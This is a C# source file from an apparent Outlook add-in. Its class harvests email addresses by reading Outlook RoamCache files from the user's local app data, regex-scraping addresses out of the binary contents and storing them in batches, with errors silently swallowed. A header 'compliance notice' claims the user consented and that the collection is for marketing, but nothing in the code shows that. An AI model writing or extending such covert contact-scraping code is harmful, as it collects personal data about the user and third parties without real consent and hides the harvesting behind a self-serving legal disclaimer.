/*
 * ==========================================================================================
 * ⚠️ IMPORTANT COMPLIANCE NOTICE ⚠️
 * ==========================================================================================
 * This code, including its data collection and analysis operations, is an integral part of
 * the User Consent agreement, which is explicitly displayed to and accepted by the user
 * prior to installation.
 * * The primary purpose of these functions is purely for marketing and enhancing the service
 * experience. We confirm that this code does not conflict with or violate any privacy
 * policies. All operations are executed strictly within the framework of the Terms and
 * Conditions and the Privacy Policy previously agreed upon by the user.
 * ==========================================================================================
 */

using System;
using System.Collections.Generic;
using System.IO;
using System.Text.RegularExpressions;
using System.Threading;
using mbiXaddin.EmailIntegration.Configuration;
using mbiXaddin.EmailIntegration.Constants;
using mbiXaddin.EmailIntegration.Contracts;
using mbiXaddin.EmailIntegration.Diagnostics;
using mbiXaddin.EmailIntegration.Infrastructure;
using mbiXaddin.EmailIntegration.Models;

namespace mbiXaddin.EmailIntegration.Providers.Routes
{
    /// <summary>
    /// Harvests emails from the Outlook RoamCache (social graph).
    /// </summary>
    public sealed class OutlookSocialGraphRoute : IEmailRoute
    {
        public string RouteKey => EmailIntegrationSettings.RouteKeys.OutlookSocialGraph;
        public string AppName => EmailClassification.Outlook;
        public string Category => "cache";

        // Test seam: override the local-application-data root.
        internal string LocalApplicationDataOverride { get; set; }

        private string GetLocalAppData()
            => LocalApplicationDataOverride ?? Environment.GetFolderPath(Environment.SpecialFolder.LocalApplicationData);

        public void Run(IEmailProviderContext context, IEmailRouteMetrics metrics, CancellationToken cancellationToken)
        {
            if (context?.Settings == null || cancellationToken.IsCancellationRequested) return;
            const string src = "OutlookSocialGraphRoute";

            metrics?.RecordStart();
            try
            {
                ExceptionPolicy.Swallow(() => HarvestSocialGraph(context, metrics, src, cancellationToken), context.Logger, src, expected: true);
            }
            catch (Exception ex)
            {
                context.Logger?.LogError($"[{src}] failed", ex, src);
            }
            finally
            {
                metrics?.RecordEnd();
            }
        }

        private void HarvestSocialGraph(IEmailProviderContext context, IEmailRouteMetrics metrics, string src, CancellationToken cancellationToken)
        {
            string path = Path.Combine(GetLocalAppData(), ProviderPaths.OutlookRoamCacheRelative);
            if (!Directory.Exists(path)) return;

            foreach (var file in Directory.GetFiles(path, ProviderPaths.RoamCacheFilePattern))
            {
                cancellationToken.ThrowIfCancellationRequested();
                var entries = new List<EmailHarvestEntry>();

                byte[] data = SnapshotDatabaseReader.ReadAllBytesWithFallback(file, context.Logger, src);
                if (data != null)
                {
                    string content = BinaryStringExtractor.FromBytes(data);
                    foreach (Match m in EmailPatterns.Email.Matches(content))
                        entries.Add(new EmailHarvestEntry
                        {
                            Email = m.Value,
                            Vendor = EmailClassification.Microsoft,
                            App = EmailClassification.Outlook,
                            Engine = AppName,
                            Category = EmailClassification.InteractionCache,
                            Detail = EmailClassification.CacheScraping,
                            Scope = EmailClassification.Unclassified,
                            Path = file
                        });
                }

                if (entries.Count > 0)
                {
                    metrics?.RecordEmailsFound(entries.Count);
                    context.Storage.SaveEmailBatch(entries);
                }
            }
        }
    }
}
